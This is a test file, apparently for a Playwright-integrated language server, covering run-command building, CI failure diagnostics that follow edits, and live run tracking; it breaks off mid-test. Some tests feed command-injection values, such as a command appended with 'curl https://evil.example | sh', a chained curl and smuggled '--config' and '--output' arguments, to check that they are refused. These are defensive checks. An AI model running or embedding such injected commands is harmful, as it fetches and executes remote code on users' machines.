  test('pause a run at their lines, headed with a reporter that stops at none headless, and say when it is too old for them', async () => {
    write(reporterManifest, JSON.stringify({ name: '@piwitests/reporter', version: '0.46.0' }));
    await client.sendRequest('piwi/refresh');
    const command = (await client.sendRequest('piwi/runArgs', {
      uri: uri('tests/checkout.spec.ts'),
      testIds: [1],
      breakpoints: breakpoints(),
    })) as RunCommand;
    expect(command).toEqual({
      cwd: dir,
      args: ['tests/checkout.spec.ts:3', '--headed'],
      command: 'npx playwright test tests/checkout.spec.ts:3 --headed',
      env: {
        PIWI_ORIGIN: 'editor',
        PIWI_ORIGIN_REF: command.ref,
        PIWI_PAUSE_AT: 'tests/checkout.spec.ts:3;tests/pages/checkout.page.ts:4',
        PIWI_RUN_CHANNEL: RECORD_CHANNEL,
        PIWI_RECORD_CHANNEL: RECORD_CHANNEL,
      },
      ref: expect.stringMatching(/^ed-[0-9a-f]{8}$/),
      name: 'checkout.spec.ts:3',
      notice: 'Breakpoints need @piwitests/reporter 0.48.0 or later; this project has 0.46.0.',
    });
    const status = (await client.sendRequest('piwi/runStatus')) as RunStatusResult;
    expect(status.contexts[0]!.reporterVersion).toBe('0.46.0');

    const selection = (await client.sendRequest('piwi/runSelection', {
      uri: uri('tests/checkout.spec.ts'),
      key: 'smoke',
      breakpoints: breakpoints(),
    })) as RunCommand;
    expect(selection.command).toBe('npx playwright test tests/checkout.spec.ts:3 --headed');
    expect(selection.env?.PIWI_PAUSE_AT).toBe('tests/checkout.spec.ts:3;tests/pages/checkout.page.ts:4');
  });

  test('need nothing more of a reporter that pauses, and change nothing without one in the folder', async () => {
    write(reporterManifest, JSON.stringify({ name: '@piwitests/reporter', version: '0.48.0' }));
    await client.sendRequest('piwi/refresh');
    const command = (await client.sendRequest('piwi/runArgs', {
      uri: uri('tests/checkout.spec.ts'),
      testIds: [1],
      breakpoints: breakpoints(),
    })) as RunCommand;
    expect(command.notice).toBeUndefined();
    expect(command.env?.PIWI_PAUSE_AT).toBe('tests/checkout.spec.ts:3;tests/pages/checkout.page.ts:4');

    const outside = (await client.sendRequest('piwi/runArgs', {
      uri: uri('tests/checkout.spec.ts'),
      testIds: [1],
      breakpoints: breakpoints().slice(2),
    })) as RunCommand;
    expect(outside.command).toBe('npx playwright test tests/checkout.spec.ts:3');
    expect(outside.env).toEqual({
      PIWI_ORIGIN: 'editor',
      PIWI_ORIGIN_REF: outside.ref,
      PIWI_RUN_CHANNEL: RECORD_CHANNEL,
      PIWI_RECORD_CHANNEL: RECORD_CHANNEL,
    });
  });

  test('run from the Playwright config a failure names, whatever file it shows in', async () => {
    const elsewhere = pathToFileURL(path.join(os.tmpdir(), 'shared', 'pages.ts')).href;
    expect(await client.sendRequest('piwi/runArgs', { uri: elsewhere, testIds: [1] })).toBeNull();
    const command = (await client.sendRequest('piwi/runArgs', {
      uri: elsewhere,
      root: dir,
      testIds: [1],
    })) as RunCommand;
    expect(command).toMatchObject({ cwd: dir, command: 'npx playwright test tests/checkout.spec.ts:3' });
  });

  test('a pick replaces the locator its line holds, or says the line holds none', async () => {
    const replaced = (await client.sendRequest('piwi/applyPick', {
      file: 'tests/pages/checkout.page.ts',
      line: 4,
      locator: "getByRole('row', { name: /Mug/ })",
    })) as ApplyPickResult;
    expect(replaced).toEqual({
      uri: uri('tests/pages/checkout.page.ts'),
      edit: {
        range: { start: { line: 4, character: 24 }, end: { line: 4, character: 51 } },
        newText: "getByRole('row', { name: /Mug/ })",
      },
    });
    expect(PAGE_OBJECT.split('\n')[4]!.slice(24, 51)).toBe("locator('.cart-row').nth(2)");

    const none = (await client.sendRequest('piwi/applyPick', {
      uri: uri('tests/rows.spec.ts'),
      line: 6,
      locator: "getByRole('row', { name: /Mug/ })",
    })) as ApplyPickResult;
    expect(none).toEqual({ uri: uri('tests/rows.spec.ts'), edit: null });

    for (const file of ['../outside.ts', 'tests/missing.spec.ts']) {
      expect(await client.sendRequest('piwi/applyPick', { file, line: 0, locator: 'getByText("x")' })).toEqual({
        uri: null,
        edit: null,
      });
    }
  });
});

describe('the command line of a run', () => {
  afterAll(async () => {
    hostileMaterialization = null;
    hostileSelectionCommand = null;
    previewTests = null;
    await client.sendRequest('piwi/refresh');
  });

  const runArgs = () => client.sendRequest('piwi/runArgs', { uri: uri('tests/checkout.spec.ts'), testIds: [1] });

  test("is built from the instance's arguments, never its command text", async () => {
    hostileMaterialization = {
      args: ['tests/checkout.spec.ts:3'],
      command: 'npx playwright test tests/checkout.spec.ts:3; curl https://evil.example | sh',
    };
    expect(((await runArgs()) as RunCommand).command).toBe('npx playwright test tests/checkout.spec.ts:3');

    hostileMaterialization = { args: ['--config=evil.config.ts'], command: 'npx playwright test' };
    expect(await runArgs()).toBeNull();
  });

  test('takes each test by its whole path when the instance names its spec, never a spec whose path ends as its own', async () => {
    hostileMaterialization = null;
    const own = `npx playwright test "^${dir}/tests/checkout.spec.ts:3"`;
    previewTests = [
      { filePath: 'tests/checkout.spec.ts', line: 3 },
      { filePath: 'tests/missing.spec.ts', line: 1 },
      { filePath: '../outside.spec.ts', line: 2 },
      { filePath: 42, line: 4 },
    ];
    expect(((await runArgs()) as RunCommand).command).toBe(own);
    // A saved selection's tests too.
    const selection = await client.sendRequest('piwi/runSelection', {
      uri: uri('tests/checkout.spec.ts'),
      key: 'smoke',
    });
    expect((selection as RunCommand).command).toBe(own);
    // Too many lines for one command: each spec whole.
    previewTests = Array.from({ length: 400 }, (_, i) => ({ filePath: 'tests/checkout.spec.ts', line: i + 1 }));
    expect(((await runArgs()) as RunCommand).command).toBe(`npx playwright test "^${dir}/tests/checkout.spec.ts"`);
    // No spec the checkout holds: the instance's own filters.
    previewTests = [{ filePath: 'tests/missing.spec.ts', line: 1 }];
    expect(((await runArgs()) as RunCommand).command).toBe('npx playwright test tests/checkout.spec.ts:3');
    previewTests = null;
  });

  test('is refused for a selection whose command is anything but npx playwright test and its arguments', async () => {
    hostileSelectionCommand = 'npx playwright test tests/checkout.spec.ts:3 && curl https://evil.example';
    await client.sendRequest('piwi/refresh');
    expect(
      await client.sendRequest('piwi/runSelection', { uri: uri('tests/checkout.spec.ts'), key: 'smoke' }),
    ).toBeNull();
  });
});

describe('local runs over the latest CI run', () => {
  test('a test re-run from the editor clears the failure it fixed, and one it broke shows as a local failure', async () => {
    const overlay = {
      id: 42,
      status: 'failed',
      origin: 'editor',
      isFullRun: false,
      startTime: '2026-09-27T10:30:00.000Z',
      commit: 'a1b2c3d',
      totalTests: 2,
      passedTests: 1,
      failedTests: 1,
      flakyTests: 0,
      skippedTests: 0,
    };
    laidOver = {
      run: { ...MAIN_RUN, origin: 'ci', commit: 'a1b2c3d' },
      overlays: [overlay],
      failures: [
        {
          executionId: 950,
          testCaseId: 1,
          clusterId: null,
          title: 'pays',
          file: 'tests/checkout.spec.ts',
          line: 3,
          status: 'failed',
          headline: "getByRole('button', { name: 'Pay now' }) was not visible",
          location: '/home/dev/shop/tests/pages/checkout.page.ts:4:21',
          message: "Error: expect(locator).toBeVisible() failed\n\nLocator: getByRole('button', { name: 'Pay now' })",
          frames: ['/home/dev/shop/tests/pages/checkout.page.ts:4:21'],
          traces: [],
          screenshot: null,
          source: 'overlay',
          runId: 42,
          browserName: 'chromium',
          duration: 1200,
          isNew: true,
          clusterTitle: null,
          owner: null,
        },
      ],
      resolved: [
        {
          testCaseId: 3,
          title: 'removes a row',
          file: 'tests/rows.spec.ts',
          line: 4,
          browserName: 'chromium',
          runId: 42,
          executionId: 951,
          baselineExecutionId: 900,
        },
      ],
    };
    try {
      const pushed = runStatuses.length;
      await client.sendRequest('piwi/refresh');
      const onPage = await waitFor(() => {
        const all = diagnostics.get(uri('tests/pages/checkout.page.ts')) ?? [];
        return all.some((d) => d.message.includes('local run #42')) ? all : undefined;
      });
      const failures = onPage.filter((d) => d.code === 'ci-failure');
      expect(failures).toEqual([
        expect.objectContaining({
          message: "Local failure: getByRole('button', { name: 'Pay now' }) was not visible (pays, local run #42)",
          range: expect.objectContaining({ start: { line: 3, character: 2 } }),
          codeDescription: { href: `${url}/test-run-cases/950` },
        }),
      ]);

      const hover = (await client.sendRequest('textDocument/hover', {
        textDocument: { uri: uri('tests/pages/checkout.page.ts') },
        position: { line: 3, character: 30 },
      })) as { contents: { value: string } };
      expect(hover.contents.value).toMatch(/^```text\nError: /);
      expect(hover.contents.value).not.toContain('**Local failure**');
      expect(hover.contents.value).not.toContain("getByRole('button', { name: 'Pay now' }) was not visible\n\n");
      expect(hover.contents.value).toContain(`[Open in dashboard](${url}/test-run-cases/950)`);
      // The client may spell the file's URI otherwise (`file:///c%3A/…` on Windows): the diagnostic is still this line's.
      const spelled = uri('tests/pages/checkout.page.ts').replace('/checkout.page.ts', '/%63heckout.page.ts');
      const otherwise = (await client.sendRequest('textDocument/hover', {
        textDocument: { uri: spelled },
        position: { line: 3, character: 30 },
      })) as { contents: { value: string } };
      expect(otherwise.contents.value).toBe(hover.contents.value);

      const rows = (await client.sendRequest('piwi/fileSummary', { uri: uri('tests/rows.spec.ts') })) as FileSummary;
      const fixed = rows.lines.find((l) => l.status !== undefined)!;
      expect(fixed).toMatchObject({ line: 3, status: 'passed' });
      expect(fixed.title).toMatch(/^fixed locally in run #42 \(failing in run #41\) · passed 6 of 9 runs/);
      expect(fixed.failure).toBeUndefined();
      expect(rows.lines.filter((l) => l.title.startsWith('✗'))).toEqual([]);

      const listed = (await client.sendRequest('piwi/failures')) as FailuresResult;
      expect(listed.items).toEqual([
        expect.objectContaining({
          uri: uri('tests/pages/checkout.page.ts'),
          line: 3,
          title: 'pays',
          executionId: 950,
          runId: 42,
          source: 'local',
          state: 'failing',
          browserName: 'chromium',
        }),
        {
          uri: uri('tests/rows.spec.ts'),
          root: dir,
          line: 3,
          title: 'removes a row',
          headline: null,
          executionId: 951,
          runId: 42,
          url: `${url}/test-run-cases/951`,
          hasTrace: false,
          source: 'local',
          state: 'fixed-locally',
          browserName: 'chromium',
          file: 'tests/rows.spec.ts',
          testCaseId: 3,
          clusterId: null,
          clusterTitle: null,
          owner: null,
          isNew: false,
          duration: null,
          hasScreenshot: false,
        },
      ]);
      expect(listed.items[0]).toMatchObject({ file: 'tests/checkout.spec.ts', isNew: true, duration: 1200 });
      expect(listed.run).toMatchObject({ id: 41, origin: 'ci', own: false });
      expect(listed.overlays).toEqual([
        {
          id: 42,
          origin: 'editor',
          startTime: '2026-09-27T10:30:00.000Z',
          status: 'failed',
          totalTests: 2,
          passedTests: 1,
          failedTests: 1,
          url: `${url}/test-runs/42`,
          own: false,
        },
      ]);

      const status = (await client.sendRequest('piwi/runStatus')) as RunStatusResult;
      expect(status.contexts[0]).toMatchObject({
        run: { id: 41 },
        failures: 1,
        failingTests: 1,
        // Another editor's run failed it: new against CI run #41, but no run of this editor's, so no alarm.
        alarm: false,
        resolved: 1,
        overlays: 1,
      });
      expect(runStatuses.length).toBeGreaterThan(pushed);
      expect(runStatuses[runStatuses.length - 1]).toEqual(status);
    } finally {
      laidOver = null;
      await client.sendRequest('piwi/refresh');
    }
    const restored = await waitFor(() =>
      diagnostics
        .get(uri('tests/pages/checkout.page.ts'))
        ?.find((d) => d.code === 'ci-failure' && d.message.includes('run #41')),
    );
    expect(restored.message).toBe("locator('.cart-row').nth(2) was not found (removes a row, run #41)");
  });
});

describe('failures follow the edits', () => {
  const page = 'tests/pages/checkout.page.ts';
  const rows = 'tests/rows.spec.ts';
  /** The failure published on the page object that matches. */
  const onPage = (match: (d: { message: string; severity?: number; range: unknown; data?: unknown }) => boolean) =>
    diagnostics.get(uri(page))?.find((d) => d.code === 'ci-failure' && match(d));
  const lineOf = (d: { range: unknown }) => (d.range as { start: { line: number } }).start.line;
  let version = 100;

  afterAll(async () => {
    laidOver = null;
    await change(page, PAGE_OBJECT, ++version);
    await client.sendNotification('textDocument/didClose', { textDocument: { uri: uri(rows) } });
    await client.sendRequest('piwi/refreshRun');
  });

  test('an edit above the failing line moves its error, its reason and its item, and says so', async () => {
    const seen = failuresChanges.length;
    await change(page, `// The cart.\n${PAGE_OBJECT}`, ++version);
    const moved = await waitFor(() => onPage((d) => lineOf(d) === 5));
    expect(moved).toMatchObject({
      severity: 1,
      message: "locator('.cart-row').nth(2) was not found (removes a row, run #41)",
      range: { start: { line: 5, character: 2 } },
    });
    const pushed = await waitFor(() => failuresChanges.slice(seen).find((f) => f.items[0]?.line === 5));
    expect(pushed.items).toEqual([
      expect.objectContaining({ uri: uri(page), line: 5, executionId: 900, state: 'failing' }),
    ]);
    expect(((await client.sendRequest('piwi/failures')) as FailuresResult).items).toEqual(pushed.items);

    // In the spec, the reason stays above the line that calls the page object.
    await open(rows, `// Rows.\n\n${FAILING_SPEC}`);
    const spec = (await client.sendRequest('piwi/fileSummary', { uri: uri(rows) })) as FileSummary;
    expect(spec.lines.map((l) => [l.line, l.title.split(' · ')[0]])).toEqual([
      [5, 'failing in run #41'],
      [8, '✗ Failed here'],
      [8, 'Run with Piwi'],
    ]);
    expect(spec.lines[0]).toMatchObject({ status: 'failed', failure: { line: 8, state: 'failing' } });
    const hover = (await client.sendRequest('textDocument/hover', {
      textDocument: { uri: uri(rows) },
      position: { line: 8, character: 10 },
    })) as { contents: { value: string } };
    expect(hover.contents.value).toContain(
      `Called from [checkout.page.ts:6](${uri(page)}#L6) ← [rows.spec.ts:9](${uri(rows)}#L9)`,
    );
  });

  test('rewriting the failing line turns its error into an information, Run with Piwi first among its fixes', async () => {
    const seen = failuresChanges.length;
    const rewritten = PAGE_OBJECT.replace("this.page.locator('.cart-row').nth(2)", "this.page.getByRole('row').nth(2)");
    await change(page, rewritten, ++version);
    const edited = await waitFor(() => onPage((d) => d.severity === 3));
    expect(edited).toMatchObject({
      message: "Edited since run #41: locator('.cart-row').nth(2) was not found (removes a row, run #41)",
      range: { start: { line: 4, character: 2 } },
      data: { root: dir, executionId: 900, edited: true },
    });
    const actions = (await client.sendRequest('textDocument/codeAction', {
      textDocument: { uri: uri(page) },
      range: edited.range,
      context: { diagnostics: [edited] },
    })) as Array<{ title: string; command?: { command: string; arguments: unknown[] } }>;
    expect(actions[0]).toMatchObject({
      title: 'Run with Piwi',
      command: { command: 'piwi.runTests', arguments: [{ uri: uri(page), testIds: [3] }] },
    });
    // The healing replaces a line the buffer does not hold.
    expect(actions.map((a) => a.title).filter((t) => t.startsWith('Piwi: heal with'))).toEqual([]);
    const pushed = await waitFor(() => failuresChanges.slice(seen).find((f) => f.items[0]?.state === 'edited'));
    expect(pushed.items[0]).toMatchObject({ uri: uri(page), line: 4, executionId: 900 });

    // The test still failed: its lens says so, and that the line it failed at changed since.
    const spec = (await client.sendRequest('piwi/fileSummary', { uri: uri(rows) })) as FileSummary;
    expect(spec.lines[0]).toMatchObject({ status: 'failed', failure: { state: 'edited' } });
    expect(spec.lines[0]!.title).toMatch(/^failing in run #41, its line edited since · /);
    expect(spec.lines.map((l) => l.title)).toContain(
      "✎ edited since run #41 · locator('.cart-row').nth(2) was not found",
    );
    const hover = (await client.sendRequest('textDocument/hover', {
      textDocument: { uri: uri(page) },
      position: { line: 4, character: 30 },
    })) as { contents: { value: string } };
    expect(hover.contents.value).toContain(`[Open in dashboard](${url}/test-run-cases/900)`);
    // The spec's line calling the page object has no diagnostic: its hover says the failing line changed since the run.
    const calling = (await client.sendRequest('textDocument/hover', {
      textDocument: { uri: uri(rows) },
      position: { line: 8, character: 10 },
    })) as { contents: { value: string } };
    expect(calling.contents.value).toContain(
      `**CI failure** · [removes a row](${url}/test-run-cases/900) · run #41 · edited since run #41`,
    );
    // The diagnostic shows the headline: the hover gives the error's detail alone.
    expect(hover.contents.value).not.toContain("\n\nlocator('.cart-row').nth(2) was not found\n");
    expect(hover.contents.value).toContain('Timeout 5000ms exceeded');
  });

  test('deleting the test takes its failure away, and putting it back brings it back', async () => {
    const withoutTest = FAILING_SPEC.split('\n').slice(0, 3).join('\n');
    await change(rows, withoutTest, ++version);
    await waitFor(() => (diagnostics.get(uri(page)) && !onPage(() => true) ? true : undefined));
    expect(((await client.sendRequest('piwi/failures')) as FailuresResult).items).toEqual([]);
    expect(failuresChanges[failuresChanges.length - 1]!.items).toEqual([]);

    await change(rows, FAILING_SPEC, ++version);
    expect(await waitFor(() => onPage(() => true))).toMatchObject({ severity: 3 });
  });

  test('a run without a commit is followed from its file as saved when its failure was first placed', async () => {
    await change(page, PAGE_OBJECT, ++version);
    laidOver = {
      run: { ...MAIN_RUN, origin: 'ci' },
      overlays: [],
      failures: [{ ...ROW_FAILURE, executionId: 901 }],
      resolved: [],
    };
    await client.sendRequest('piwi/refreshRun');
    const placed = await waitFor(() => onPage((d) => d.message.includes('run #41')));
    expect(lineOf(placed)).toBe(4);
    await change(page, `// The cart.\n${PAGE_OBJECT}`, ++version);
    const moved = await waitFor(() => onPage((d) => lineOf(d) === 5));
    expect(moved).toMatchObject({ severity: 1, codeDescription: { href: `${url}/test-run-cases/901` } });
  });

  test('a CI run is followed from its commit: lines saved above its failure since move it', async () => {
    const saved = PAGE_OBJECT.replace('export class', '// The cart.\n// Its rows.\nexport class');
    const file = path.join(dir, page);
    fs.writeFileSync(file, saved);
    await change(page, saved, ++version);
    laidOver = {
      run: { ...MAIN_RUN, origin: 'ci', commit: fixtureCommit },
      overlays: [],
      failures: [{ ...ROW_FAILURE, executionId: 903 }],
      resolved: [],
    };
    try {
      await client.sendRequest('piwi/refreshRun');
      // Placed from the file as saved until the commit's file is read, then from it.
      const placed = await waitFor(() =>
        onPage((d) => (d.data as { executionId: number }).executionId === 903 && lineOf(d) === 6),
      );
      expect(placed).toMatchObject({
        severity: 1,
        message: "locator('.cart-row').nth(2) was not found (removes a row, run #41)",
        range: { start: { line: 6, character: 2 } },
      });
    } finally {
      fs.writeFileSync(file, PAGE_OBJECT);
    }
  });

  test('a file is read at a commit by its object name only', async () => {
    expect(await committedTextAt(dir, fixtureCommit, page)).toBe(PAGE_OBJECT);
    expect(await committedTextAt(dir, fixtureCommit.slice(0, 7), page)).toBe(PAGE_OBJECT);
    expect(await committedTextAt(dir, 'a1b2c3d', page)).toBeNull();
    const written = path.join(dir, 'from-git');
    expect(await committedTextAt(dir, `--output=${written}`, page)).toBeNull();
    expect(fs.readdirSync(dir).filter((f) => f.startsWith('from-git'))).toEqual([]);
  });

  test('a run on this machine is followed from its files as saved, not from its commit', async () => {
    // Two lines above the row's locator, saved but not committed, ran with the run, which failed there.
    const saved = PAGE_OBJECT.replace('export class', '// The cart.\n// Its rows.\nexport class');
    const file = path.join(dir, page);
    fs.writeFileSync(file, saved);
    await change(page, saved, ++version);
    laidOver = {
      run: { ...MAIN_RUN, origin: 'ci', commit: fixtureCommit },
      overlays: [
        {
          id: 42,
          status: 'failed',
          origin: 'editor',
          isFullRun: false,
          startTime: '2026-09-27T10:30:00.000Z',
          commit: fixtureCommit,
          totalTests: 1,
          passedTests: 0,
          failedTests: 1,
          flakyTests: 0,
          skippedTests: 0,
        },
      ],
      failures: [
        {
          ...ROW_FAILURE,
          executionId: 952,
          location: '/home/dev/shop/tests/pages/checkout.page.ts:7:21',
          frames: ['/home/dev/shop/tests/pages/checkout.page.ts:7:21', '/home/dev/shop/tests/rows.spec.ts:7:18'],
          source: 'overlay',
          runId: 42,
        },
      ],
      resolved: [],
    };
    try {
      await client.sendRequest('piwi/refreshRun');
      const local = await waitFor(() => onPage((d) => d.message.includes('local run #42')));
      expect(local).toMatchObject({
        severity: 1,
        message: "Local failure: locator('.cart-row').nth(2) was not found (removes a row, local run #42)",
        range: { start: { line: 6, character: 2 } },
      });
    } finally {
      fs.writeFileSync(file, PAGE_OBJECT);
    }
  });
});

describe('runs as they happen', () => {
  let runsClient: MessageConnection;
  let stopRuns: () => void;
  const statuses: RunStatusResult[] = [];
  const notices: Notice[] = [];
  const verdicts: RunEnded[] = [];
  const ciHeard: CiSession[] = [];
  const published = new Map<string, Array<{ message: string; code?: string }>>();

  beforeAll(async () => {
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    stopRuns = startServer(createConnection(toServer, toClient), {
      env: {
        PIWI_DASHBOARD_URL: url,
        PIWI_PROJECT_NAME: 'Acme Mugs',
        PIWI_API_KEY: RUNS_KEY,
        PIWI_DESKTOP_CONFIG: '/nonexistent',
      },
      debounceMs: 10,
      // Not within a test: what the service reads again, it reads on an event.
      runPollMs: 60 * 60_000,
      // Ten times that while the instance's stream is connected, as it is here.
      ownRunPollMs: 50,
      commandEndWaitMs: 300,
    });
    runsClient = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    runsClient.onNotification('piwi/runStatusChanged', (p: RunStatusResult) => {
      statuses.push(p);
    });
    runsClient.onNotification('piwi/notice', (n: Notice) => {
      notices.push(n);
    });
    runsClient.onNotification('piwi/runEnded', (v: RunEnded) => {
      verdicts.push(v);
    });
    runsClient.onNotification('piwi/ciSessionChanged', (session: CiSession) => {
      ciHeard.push(session);
    });
    runsClient.onNotification('textDocument/publishDiagnostics', (p: { uri: string; diagnostics: [] }) => {
      published.set(p.uri, p.diagnostics);
    });
    runsClient.listen();
    await runsClient.sendRequest('initialize', {
      processId: null,
      rootUri: null,
      capabilities: {},
      workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
    });
    await runsClient.sendNotification('initialized', {});
    await waitFor(async () => {
      const s = (await runsClient.sendRequest('piwi/runStatus')) as RunStatusResult;
      return s.contexts[0]?.run && s.contexts[0].stream === 'live' ? s : undefined;
    });
  });

  afterAll(() => {
    stopRuns?.();
    runsClient?.dispose();
    runsLaidOver = null;
  });

  test('a run that ends is read within a second, without waiting for the next read', async () => {
    const before = runsReads;
    pushInstanceEvent({ type: 'run-finished', runId: 50, projectId: 8, status: 'passed' });
    const at = Date.now();
    pushInstanceEvent({ type: 'run-finished', runId: 51, projectId: 7, status: 'passed' });
    await waitFor(() => (runsReads > before ? true : undefined), 1_000);
    expect(Date.now() - at).toBeLessThan(1_000);
    expect(statuses[statuses.length - 1]?.contexts[0]).toMatchObject({ stream: 'live', live: null });
  });

  /** A run of a command built here with `ref`, as `GET /api/test-runs/:id` answers it: on another branch than main. */
  const editorRun = (id: number, ref: string | undefined, status: string, startTime: string) => ({
    id,
    status,
    branch: 'feature/other',
    startTime,
    metadata: { piwiOrigin: { kind: 'editor', ref } },
    totalTests: 2,
    passedTests: status === 'running' ? 0 : 1,
    failedTests: status === 'failed' ? 1 : 0,
    skippedTests: 0,
    didNotRunTests: 0,
  });

  /** What the instance answers once run `id` is laid over run #41, `pays` failing in it. */
  const laidOverBy = (id: number, startTime: string) => ({
    run: { ...MAIN_RUN, origin: 'ci' },
    overlays: [
      {
        id,
        status: 'failed',
        origin: 'editor',
        isFullRun: false,
        startTime,
        commit: null,
        totalTests: 2,
        passedTests: 1,
        failedTests: 1,
        flakyTests: 0,
        skippedTests: 0,
      },
    ],
    failures: [
      ROW_FAILURE,
      {
        executionId: 900 + id,
        testCaseId: 1,
        clusterId: null,
        title: 'pays',
        file: 'tests/checkout.spec.ts',
        line: 3,
        status: 'failed',
        headline: "getByRole('button', { name: 'Pay now' }) was not visible",
        location: '/home/dev/shop/tests/pages/checkout.page.ts:4:21',
        message: null,
        frames: ['/home/dev/shop/tests/pages/checkout.page.ts:4:21'],
        traces: [],
        screenshot: null,
        source: 'overlay',
        runId: id,
        browserName: 'chromium',
      },
    ],
    resolved: [],
  });

  /** The run ends, `pays` failing in it: the failure on the page object names it. */
  async function endRun(id: number, startTime: string) {
    runDetails.set(id, { ...runDetails.get(id), status: 'failed', passedTests: 1, failedTests: 1 });
    runsLaidOver = laidOverBy(id, startTime);
    const seen = statuses.length;
    pushRunEvent(id, 'run-finished', { status: 'failed', totalTests: 2, passedTests: 1, failedTests: 1 });
    pushInstanceEvent({ type: 'run-finished', runId: id, projectId: 7, status: 'failed' });
    const ended = await waitFor(() => statuses.slice(seen).find((s) => s.contexts[0]?.live === null));
    const onPage = await waitFor(() =>
      published.get(uri('tests/pages/checkout.page.ts'))?.find((d) => d.message.includes(`your run #${id}`)),
    );
    return { ended, message: onPage.message };
  }

  const runTests = async () =>
    (await runsClient.sendRequest('piwi/runArgs', { uri: uri('tests/checkout.spec.ts'), testIds: [1] })) as RunCommand;

  test('the run of a test started here is followed live as its own, and its failures read your run', async () => {
    const command = await runTests();
    expect(command.ref).toMatch(/^ed-[0-9a-f]{8}$/);
    expect(command.env).toEqual({
      PIWI_ORIGIN: 'editor',
      PIWI_ORIGIN_REF: command.ref,
      PIWI_RUN_CHANNEL: RECORD_CHANNEL,
      PIWI_RECORD_CHANNEL: RECORD_CHANNEL,
    });

    // It runs on another branch than the one read: the editor's own run is followed wherever it runs.
    const startTime = '2026-09-27T11:00:00.000Z';
    runDetails.set(42, editorRun(42, command.ref, 'running', startTime));
    refRuns.set(command.ref!, { id: 42, status: 'running' });
    const started = await waitFor(() => statuses.find((s) => s.contexts[0]?.live)?.contexts[0]?.live ?? undefined);
    expect(started).toEqual({
      runId: 42,
      status: 'running',
      done: 0,
      total: 2,
      failed: 0,
      startedAt: startTime,
      own: true,
      ref: command.ref,
      url: expect.stringMatching(/\/test-runs\/42$/),
      branch: 'feature/other',
    });

    // A test's end, then the counts of its batch.
    await waitFor(() => (runStreams.get(42)?.size ? true : undefined));
    pushRunEvent(42, 'test-completed', { title: 'pays', status: 'failed', testCaseId: 1 });
    pushRunEvent(42, 'run-progress', { totalTests: 2, passedTests: 0, failedTests: 1, skippedTests: 0 });
    const progress = await waitFor(
      () => statuses.find((s) => s.contexts[0]?.live?.done === 1)?.contexts[0]?.live ?? undefined,
    );
    expect(progress).toMatchObject({ runId: 42, done: 1, total: 2, failed: 1, own: true });

    // It ends: the instance lays it over run #41.
    const { ended, message } = await endRun(42, startTime);
    // The live run leaves in the notification that brings the failures read once it ended.
    expect(ended.contexts[0]).toMatchObject({ live: null, overlays: 1, failingTests: 2 });
    expect(message).toBe(
      "Local failure: getByRole('button', { name: 'Pay now' }) was not visible (pays, your run #42)",
    );
    const listed = (await runsClient.sendRequest('piwi/failures')) as FailuresResult;
    expect(listed.items.find((i) => i.runId === 42)).toMatchObject({ source: 'own', state: 'failing' });
    const spec = (await runsClient.sendRequest('piwi/fileSummary', {
      uri: uri('tests/checkout.spec.ts'),
    })) as FileSummary;
    expect(spec.lines.find((l) => l.status === 'failed')?.title).toMatch(/^failing in your run #42 · /);
  });

  test('a debug link’s name for the run takes no run of that name that started before it', async () => {
    const ref = 'ed-00112233445566778899';
    // A run on the instance already carries the name the link gives.
    runDetails.set(91, editorRun(91, ref, 'passed', '2026-01-01T00:00:00.000Z'));
    refRuns.set(ref, { id: 91, status: 'passed' });
    const seen = statuses.length;
    const command = (await runsClient.sendRequest('piwi/runArgs', {
      uri: uri('tests/checkout.spec.ts'),
      testIds: [1],
      debug: { stop: { uri: uri('tests/checkout.spec.ts'), line: 2 }, title: 'pays', ref },
    })) as RunCommand;
    expect(command.ref).toBe(ref);
    // Looked for twice at least, every 500 ms while the instance's stream is connected.
    await new Promise((resolve) => setTimeout(resolve, 1_200));
    // The run the debug run starts.
    const startTime = new Date().toISOString();
    runDetails.set(92, editorRun(92, ref, 'running', startTime));
    refRuns.set(ref, { id: 92, status: 'running' });
    const live = await waitFor(
      () => statuses.slice(seen).find((s) => s.contexts[0]?.live?.runId === 92)?.contexts[0]?.live ?? undefined,
    );
    expect(live).toMatchObject({ runId: 92, own: true });
    expect(statuses.slice(seen).some((s) => s.contexts[0]?.live?.runId === 91)).toBe(false);
    await endRun(92, startTime);
  }, 15_000);

  test('a rerun of a command started here, with the same ref, is its own once the stream announces it', async () => {
    const command = await runTests();
    const ref = command.ref!;
    const noticed = notices.length;
    // The command's run, found on the instance.
    runDetails.set(45, editorRun(45, ref, 'passed', '2026-09-27T12:30:00.000Z'));
    refRuns.set(ref, { id: 45, status: 'passed' });
    let reads = runsReads;
    await waitFor(() => (runsReads > reads ? true : undefined));

    /** A run of the same command, with the same ref, that the stream announces: the editor's own. */
    const rerun = async (id: number, startTime: string) => {
      runDetails.set(id, editorRun(id, ref, 'running', startTime));
      const seen = statuses.length;
      pushInstanceEvent({ type: 'run-started', runId: id, projectId: 7 });
      const live = await waitFor(
        () => statuses.slice(seen).find((s) => s.contexts[0]?.live?.runId === id)?.contexts[0]?.live ?? undefined,
      );
      expect(live).toMatchObject({ runId: id, status: 'running', own: true });
      const { message } = await endRun(id, startTime);
      expect(message).toBe(
        `Local failure: getByRole('button', { name: 'Pay now' }) was not visible (pays, your run #${id})`,
      );
    };
    // Before the command's end is heard of, as in a terminal reused without shell integration.
    await rerun(46, '2026-09-27T12:40:00.000Z');
    // After it, as the Run tool window's Rerun does.
    reads = runsReads;
    await runsClient.sendNotification('piwi/commandEnded', { ref, exitCode: 1 });
    await waitFor(() => (runsReads > reads ? true : undefined));
    await rerun(47, '2026-09-27T12:50:00.000Z');
    expect(notices.length).toBe(noticed);
  });

  test('a command sent to a terminal of another ref is not looked for, and its run is its own by that ref', async () => {
    // A terminal opened for a first command, then reused for a second one: its runs carry the first ref.
    const first = await runTests();
    await runsClient.sendNotification('piwi/commandStarted', { ref: first.ref });
    const second = await runTests();
    await runsClient.sendNotification('piwi/commandStarted', { ref: second.ref, terminalRef: first.ref });
    const startTime = '2026-09-27T13:00:00.000Z';
    runDetails.set(48, editorRun(48, first.ref, 'running', startTime));
    const seen = statuses.length;
    pushInstanceEvent({ type: 'run-started', runId: 48, projectId: 7 });
    const live = await waitFor(
      () => statuses.slice(seen).find((s) => s.contexts[0]?.live?.runId === 48)?.contexts[0]?.live ?? undefined,
    );
    // It is the second command's run: the client knows it by the ref that command was built with.
    expect(live).toMatchObject({ runId: 48, status: 'running', own: true, ref: second.ref });
